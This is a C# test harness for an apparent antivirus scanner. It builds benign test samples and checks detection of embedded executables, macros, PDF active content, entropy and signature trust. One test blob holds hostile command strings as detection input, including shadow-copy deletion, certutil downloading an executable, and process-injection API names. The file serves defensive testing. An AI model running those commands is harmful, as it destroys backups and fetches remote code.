using System.IO.Compression;
using System.Security.Cryptography;
using WindGird.UI.Services;
using WindGird.UI.Services.Engine;
using WindGird.UI.Services.Security;

var root = Path.Combine(Path.GetTempPath(), "wg_harness_" + Guid.NewGuid().ToString("N"));
Directory.CreateDirectory(root);
var fail = 0;

if (args.Length >= 2 && args[0] == "diag-api")
{
    var files = args.Length > 2 ? Directory.GetFiles(args[1], args[2]) : Directory.GetFiles(args[1]);
    var hits = 0;
    foreach (var f in files.Take(400))
    {
        var data = File.ReadAllBytes(f);
        if (data.Length > 32 * 1024 * 1024) continue;
        var r = ApiStringAnalyzer.Analyze(data);
        if (r.Score >= 4)
        {
            Console.WriteLine($"{r.Score,3} {Path.GetFileName(f),-28} {string.Join(",", r.Matched.Take(12))}");
        }
        if (r.IsSuspicious) hits++;
    }
    Console.WriteLine($"total={Math.Min(files.Length, 400)} suspicious={hits}");
    Environment.Exit(0);
}

void Check(string name, bool ok, string detail = "")
{
    Console.WriteLine($"[{(ok ? "PASS" : "FAIL")}] {name}  {detail}");
    if (!ok) fail++;
}

async Task<(ScanSummary Summary, List<ScanFinding> Findings, List<InferenceLogEntry> Logs)> Run(ScanRequest req)
{
    var findings = new List<ScanFinding>();
    var logs = new List<InferenceLogEntry>();
    var summary = await ScanEngine.RunAsync(
        req,
        f => { lock (findings) { findings.Add(f); } },
        l => { lock (logs) { logs.Add(l); } },
        _ => { },
        CancellationToken.None);
    return (summary, findings, logs);
}

try
{
    var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "notepad.exe");
    var pe = File.ReadAllBytes(notepad);
    Console.WriteLine($"notepad.exe {pe.Length} bytes, model dir {AppContext.BaseDirectory}");

    // ===== 1. 熵值 =====
    var rnd = new byte[65536];
    RandomNumberGenerator.Fill(rnd);
    var eRand = EntropyAnalyzer.Analyze(rnd);
    Check("随机数据高熵", eRand.LooksPacked && eRand.Overall > 7.9, eRand.Summary);
    var eZero = EntropyAnalyzer.Analyze(new byte[65536]);
    Check("全零数据低熵", !eZero.LooksPacked && eZero.Overall < 0.01, eZero.Summary);

    // ===== 2. 构造测试样本 =====
    var jpeg = new byte[] { 0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10, (byte)'J', (byte)'F', (byte)'I', (byte)'F', 0, 1, 1, 0, 0, 1, 0, 1, 0, 0, 0xFF, 0xD9 };
    var jpgPath = Path.Combine(root, "evil.jpg");
    using (var fs = File.Create(jpgPath))
    {
        fs.Write(jpeg);
        fs.Write(pe);
    }

    var rep = OverlayAnalyzer.Analyze(File.ReadAllBytes(jpgPath), "evil.jpg");
    Check("JPEG 尾部识别内嵌 PE", rep.HasOverlay && rep.EmbeddedPeOffset == jpeg.Length && rep.EmbeddedPeSize == pe.Length, rep.Describe());

    var zipPath = Path.Combine(root, "bundle.zip");
    using (var z = ZipFile.Open(zipPath, ZipArchiveMode.Create))
    {
        var entry = z.CreateEntry("inner/notepad_copy.exe");
        using var es = entry.Open();
        es.Write(pe);
    }

    var docxPath = Path.Combine(root, "macro.docx");
    using (var z = ZipFile.Open(docxPath, ZipArchiveMode.Create))
    {
        var entry = z.CreateEntry("word/vbaProject.bin");
        using var es = entry.Open();
        es.Write(new byte[] { 1, 2, 3, 4, 5 });
    }

    var pdfPath = Path.Combine(root, "doc.pdf");
    File.WriteAllText(pdfPath, "%PDF-1.4\n1 0 obj<< /OpenAction 2 0 R /JavaScript (app.alert(1)) >>endobj\n%%EOF\n" + new string('A', 5000));

    var binPath = Path.Combine(root, "blob.bin");
    File.WriteAllBytes(binPath, rnd);

    var cleanSample = Path.Combine(root, "clean_sample.exe");
    var sevenZip = @"C:\Program Files\7-Zip\7z.exe";
    if (File.Exists(sevenZip)) File.Copy(sevenZip, cleanSample, true);

    var subPath = Path.Combine(root, "sub", "ok.dll");
    Directory.CreateDirectory(Path.GetDirectoryName(subPath)!);
    File.Copy(notepad, subPath, true);

    // 嵌套压缩包
    var innerZip = Path.Combine(root, "temp_inner.zip");
    using (var z = ZipFile.Open(innerZip, ZipArchiveMode.Create))
    {
        var entry = z.CreateEntry("deep/notepad_deep.exe");
        using var es = entry.Open();
        es.Write(pe);
    }

    var nestedZip = Path.Combine(root, "nested", "outer.zip");
    Directory.CreateDirectory(Path.GetDirectoryName(nestedZip)!);
    using (var z = ZipFile.Open(nestedZip, ZipArchiveMode.Create))
    {
        z.CreateEntryFromFile(innerZip, "inner.zip");
    }

    // ===== 3. 单文件：notepad（PE 模型） =====
    var r1 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [notepad],
        ModelId = "speedy",
        Strength = InferenceStrength.Balanced,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true,
        ShowClean = true
    });
    Check("单文件 notepad 扫描完成", r1.Summary.FilesScanned == 1 && r1.Summary.Errors == 0, $"scanned={r1.Summary.FilesScanned} err={r1.Summary.Errors}");
    Check("notepad 命中微软签名信任放行", r1.Findings.Count == 1 && r1.Findings[0].Verdict == "trusted" && r1.Findings[0].Note.Contains("Microsoft"), r1.Findings.FirstOrDefault()?.Note ?? "no finding");
    Check("单文件产生签名信任日志", r1.Logs.Any(l => l.Kind == "推理" && l.Verdict == "trusted"), string.Join(" | ", r1.Logs.Select(l => $"{l.Kind}:{l.FileName}:{l.ScoreText}")));

    // ===== 4. 目录扫描（叠加 / 宏 / PDF / 熵 / 压缩包） =====
    var r2 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [root],
        ModelId = "speedy",
        Strength = InferenceStrength.Balanced,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true,
        ShowClean = false
    });
    Console.WriteLine($"dir summary: scanned={r2.Summary.FilesScanned} skip={r2.Summary.Skipped} err={r2.Summary.Errors} mal={r2.Summary.Malicious} sus={r2.Summary.Suspicious} arc={r2.Summary.Archives} overlay={r2.Summary.OverlayHits} macro={r2.Summary.MacroHits} entropy={r2.Summary.EntropyHits} elapsed={r2.Summary.Elapsed.TotalMilliseconds:0}ms");
    foreach (var f in r2.Findings)
    {
        Console.WriteLine($"  finding: {f.FileName} -> {f.Verdict} score={f.Score:0.0000} tags=[{string.Join(",", f.Tags)}] note={f.Note}");
    }

    // ===== 4b. 检测依据 + 增量缓存 =====
    var evilForEvidence = r2.Findings.FirstOrDefault(f => f.FileName == "evil.jpg");
    Check("误报项带检测依据（模型/签名/沙箱）", evilForEvidence?.Evidence.Any(e => e.Label == "内嵌可执行文件") == true && r2.Findings.FirstOrDefault(f => f.FileName == "doc.pdf")?.Evidence.Any(e => e.Label == "叠加数据") == true, string.Join(" | ", evilForEvidence?.Evidence.Select(e => e.Label) ?? []));
    if (File.Exists(cleanSample))
    {
        var rCache1 = await Run(new ScanRequest
        {
            Mode = ScanMode.Custom,
            CustomPaths = [root],
            ModelId = "speedy",
            Strength = InferenceStrength.Balanced,
            Threshold = 0.90,
            EnableEntropy = true,
            EnableOverlay = true,
            EnableArchive = true,
            ShowClean = false,
            EnableCache = true
        });
        var rCache2 = await Run(new ScanRequest
        {
            Mode = ScanMode.Custom,
            CustomPaths = [root],
            ModelId = "speedy",
            Strength = InferenceStrength.Balanced,
            Threshold = 0.90,
            EnableEntropy = true,
            EnableOverlay = true,
            EnableArchive = true,
            ShowClean = false,
            EnableCache = true
        });
        Check("增量缓存跳过未变化的干净 PE", rCache2.Summary.CacheHits >= 1, $"run1 cache={rCache1.Summary.CacheHits} run2 cache={rCache2.Summary.CacheHits} scanned={rCache2.Summary.FilesScanned}");
    }
    else
    {
        Console.WriteLine("[SKIP] 增量缓存测试：未找到 7z.exe");
    }
    Check("目录扫描包含压缩包解包", r2.Summary.Archives >= 1, $"archives={r2.Summary.Archives}");
    Check("目录扫描覆盖包内 PE", r2.Summary.FilesScanned >= 7, $"scanned={r2.Summary.FilesScanned}");
    Check("evil.jpg 标记可疑（内嵌 PE）", r2.Findings.Any(f => f.FileName == "evil.jpg" && f.Verdict == "suspicious" && f.Tags.Any(t => t.Contains("内嵌 PE"))));
    Check("macro.docx 标记宏文档", r2.Findings.Any(f => f.FileName == "macro.docx" && f.Verdict == "suspicious" && f.Tags.Any(t => t.Contains("宏"))));
    Check("doc.pdf 标记主动内容", r2.Findings.Any(f => f.FileName == "doc.pdf" && f.Verdict == "suspicious" && f.Tags.Any(t => t.Contains("PDF"))));
    // 目录扫描按扩展名跳过未知类型（blob.bin），未知扩展名的熵值检测由自定义单文件扫描覆盖：
    var r2b = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [binPath],
        ModelId = "speedy",
        Strength = InferenceStrength.Balanced,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true,
        ShowClean = true
    });
    Check("自定义单文件高熵检测", r2b.Findings.Count == 1 && r2b.Findings[0].Verdict == "suspicious" && r2b.Findings[0].Tags.Any(t => t.Contains("高熵")), r2b.Findings.FirstOrDefault()?.Note ?? "none");

    Check("压缩包内 PE 有推理日志", r2.Logs.Any(l => l.Kind == "推理" && l.FileName == "notepad_copy.exe"), string.Join(" | ", r2.Logs.Select(l => $"{l.Kind}:{l.FileName}:{l.Verdict}")));
    Check("解包事件有日志", r2.Logs.Any(l => l.Kind == "解包" && l.Detail.Contains("解出")));
    Check("包内干净文件不产生 finding", !r2.Findings.Any(f => f.FileName == "notepad_copy.exe"));

    // ===== 5. 内嵌 PE 达阈值判恶意（把阈值压到 0.0001 模拟命中） =====
    var r3 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [jpgPath],
        ModelId = "speedy",
        Strength = InferenceStrength.Balanced,
        Threshold = 0.0001,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true,
        ShowClean = true
    });
    Check("叠加内嵌 PE 达阈值判恶意", r3.Findings.Count == 1 && r3.Findings[0].Verdict == "malicious" && r3.Findings[0].Tags.Any(t => t.Contains("内嵌 PE 命中")), r3.Findings.FirstOrDefault()?.Note ?? "no finding");
    Check("恶意结果写入历史", HistoryStore.Added.Any(h => h.FilePath.EndsWith("evil.jpg", StringComparison.OrdinalIgnoreCase)));

    // ===== 6. 压缩包扫描（Balanced 1 层 vs Deep 2 层） =====
    var r4 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [nestedZip],
        ModelId = "speedy",
        Strength = InferenceStrength.Balanced,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true
    });
    Check("均衡强度只解 1 层", r4.Summary.Archives == 1 && !r4.Logs.Any(l => l.FileName == "notepad_deep.exe"), $"archives={r4.Summary.Archives} scanned={r4.Summary.FilesScanned}");

    var r5 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [nestedZip],
        ModelId = "speedy",
        Strength = InferenceStrength.Deep,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = true,
        EnableArchive = true
    });
    Check("深度强度嵌套解包 2 层", r5.Summary.Archives == 2 && r5.Logs.Any(l => l.FileName == "notepad_deep.exe"), $"archives={r5.Summary.Archives} scanned={r5.Summary.FilesScanned}");

    // ===== 7. 模型切换 V3.2-Max =====
    var r6 = await Run(new ScanRequest
    {
        Mode = ScanMode.Custom,
        CustomPaths = [notepad],
        ModelId = "max",
        Strength = InferenceStrength.Fast,
        Threshold = 0.90,
        EnableEntropy = true,
        EnableOverlay = false,
        EnableArchive = false,
        ShowClean = true
    });
    Check("V3.2-Max 模型可切换并推理", LocalScanner.Instance.ActiveModelFileName == "availtr_v3.2_max.onnx" && r6.Summary.FilesScanned == 1 && r6.Findings.Count == 1, $"active={LocalScanner.Instance.ActiveModelFileName} score={r6.Findings.FirstOrDefault()?.Score:0.000000}");

    // 切回默认（V3.2-Speedy）
    LocalScanner.Instance.Configure("availtr_v3.2_speedy.onnx", 1);

    // ===== 8. 智能扫描范围 =====
    var roots = ScanEngine.GetSmartRoots();
    Check("智能扫描包含系统 / 桌面 / 下载", roots.Any(r => r.Label == "System32" && r.Exists) && roots.Any(r => r.Label == "桌面") && roots.Any(r => r.Label == "下载"), string.Join(" | ", roots.Select(r => $"{r.Label}:{r.Exists}")));
    Check("分区列表非空", ScanEngine.GetDrives().Count > 0, string.Join(",", ScanEngine.GetDrives().Select(d => d.Name)));
    Check("内嵌 7z 内核可用", ArchiveScanner.IsAvailable, ArchiveScanner.Resolve7zPath() ?? "missing");

    // ===== 9. 沙箱检测 / 高危 API 字符串 =====
    var docFinding = r2.Findings.FirstOrDefault(f => f.FileName == "doc.pdf");
    Check("沙箱对 PDF 静态复核并回写结果", docFinding is not null && docFinding.SandboxVerdict == "clean" && docFinding.SandboxSummary.Contains("静态复核") && r2.Logs.Any(l => l.Kind == "沙箱" && l.FileName == "doc.pdf"), docFinding?.SandboxSummary ?? "none");
    Check("沙箱结果标签不重复", docFinding is not null && docFinding.Tags.Distinct().Count() == docFinding.Tags.Count && r2.Findings.All(f => f.Tags.Distinct().Count() == f.Tags.Count));
    var evilFinding = r2.Findings.FirstOrDefault(f => f.FileName == "evil.jpg");
    Check("evil.jpg 内嵌 PE 走动态沙箱", evilFinding is not null && evilFinding.SandboxVerdict == "clean" && evilFinding.SandboxSummary.StartsWith("动态行为分析") && r2.Logs.Any(l => l.Kind == "沙箱" && l.FileName == "evil.jpg_embedded.exe"), evilFinding?.SandboxSummary ?? "none");
    Check("目录扫描统计沙箱次数", r2.Summary.SandboxRuns >= 3, $"runs={r2.Summary.SandboxRuns} confirmed={r2.Summary.SandboxConfirmed} quarantined={r2.Summary.SandboxQuarantined}");
    Check("正常系统程序不触发 API 误报", !ApiStringAnalyzer.Analyze(pe).IsSuspicious, $"notepad api score={ApiStringAnalyzer.Analyze(pe).Score}");

    var evilBlob = System.Text.Encoding.ASCII.GetBytes(string.Join('\0', "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "CurrentVersion\\Run",
        "powershell -encodedcommand AAAA", "vssadmin delete shadows /all", "certutil -urlcache -f http://x/a.exe a.exe", "WScript.Shell"));
    var apiEvil = ApiStringAnalyzer.Analyze(evilBlob);
    Check("高危 API 字符串命中注入链", apiEvil.IsSuspicious && apiEvil.Combos.Contains("进程注入链") && apiEvil.Score >= 30, $"score={apiEvil.Score} {apiEvil.Summary}");
    var sbEvil = SandboxService.AnalyzeStatic(evilBlob, "evil.txt");
    Check("静态沙箱对强恶意字符串判恶意", sbEvil.IsMalicious && !sbEvil.Executed && sbEvil.Method == "static", sbEvil.Summary);
    var sbBenign = SandboxService.AnalyzeStatic(System.Text.Encoding.ASCII.GetBytes("hello world this is a normal readme file"), "readme.txt");
    Check("静态沙箱对普通文本判干净", sbBenign.Verdict == "clean" && sbBenign.Score == 0, sbBenign.Summary);

    // ===== 10. 发布者签名信任（微软 / 目录签名 / 非微软拒绝） =====
    var pin = AuthenticodeTrust.DefaultPublisherThumbprint;
    var kernelPath = Path.Combine(Environment.SystemDirectory, "kernel32.dll");
    var kernelTrusted = AuthenticodeTrust.IsTrustedPublisher(kernelPath, pin, out var kernelSigner);
    Check("微软签名系统文件放行（kernel32.dll）", kernelTrusted && kernelSigner.Contains("Microsoft"), kernelSigner);

    var catOnlyPath = Path.Combine(Environment.SystemDirectory, "PayloadRestrictions.dll");
    if (File.Exists(catOnlyPath))
    {
        var catTrusted = AuthenticodeTrust.IsTrustedPublisher(catOnlyPath, pin, out var catSigner);
        Check("微软目录签名文件放行（PayloadRestrictions.dll）", catTrusted && catSigner.Contains("Microsoft"), catSigner);
    }

    var unsignedPath = Path.Combine(root, "not-signed.txt");
    File.WriteAllText(unsignedPath, "not signed");
    Check("非微软/非本程序签名文件不放行", !AuthenticodeTrust.IsTrustedPublisher(unsignedPath, pin, out _), "expected false");

    var screenshotNames = new[] { "pidgenx.dll", "PayloadRestrictions.dll", "mcupdate_GenuineIntel.dll", "mcupdate_AuthenticAMD.dll", "KernelBase.dll", "kernel32.dll", "ieframe.dll" };
    var screenshotResults = screenshotNames
        .Select(n => Path.Combine(Environment.SystemDirectory, n))
        .Where(File.Exists)
        .Select(p => $"{Path.GetFileName(p)}={AuthenticodeTrust.IsTrustedPublisher(p, pin)}")
        .ToList();
    Check("截图误报的系统文件全部按微软签名放行", screenshotResults.Count > 0 && screenshotResults.All(x => x.EndsWith("=True")), string.Join(" ", screenshotResults));
}
catch (Exception ex)
{
    Console.WriteLine("EXCEPTION: " + ex);
    fail++;
}
finally
{
    try { Directory.Delete(root, true); } catch { }
}

Console.WriteLine(fail == 0 ? "=== ALL PASS ===" : $"=== {fail} FAILED ===");
return fail == 0 ? 0 : 1;